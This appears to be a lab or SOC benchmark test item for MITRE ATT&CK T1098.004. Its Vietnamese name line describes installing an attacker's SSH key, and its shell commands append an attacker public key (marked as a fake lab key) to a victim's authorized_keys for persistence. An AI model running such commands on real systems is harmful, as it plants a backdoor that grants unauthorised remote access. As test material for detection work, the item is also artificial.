# id: T1098.004-ssh-key
# attack: T1098.004
# tactic: persistence
# name: Cài khoá SSH của attacker vào authorized_keys
# executor: victim-user
mkdir -p ~/.ssh && chmod 700 ~/.ssh
echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIMiniSocBenchmarkFakeKeyOnlyForLabUse0000000 bench@attacker' >> ~/.ssh/authorized_keys
chmod 600 ~/.ssh/authorized_keys
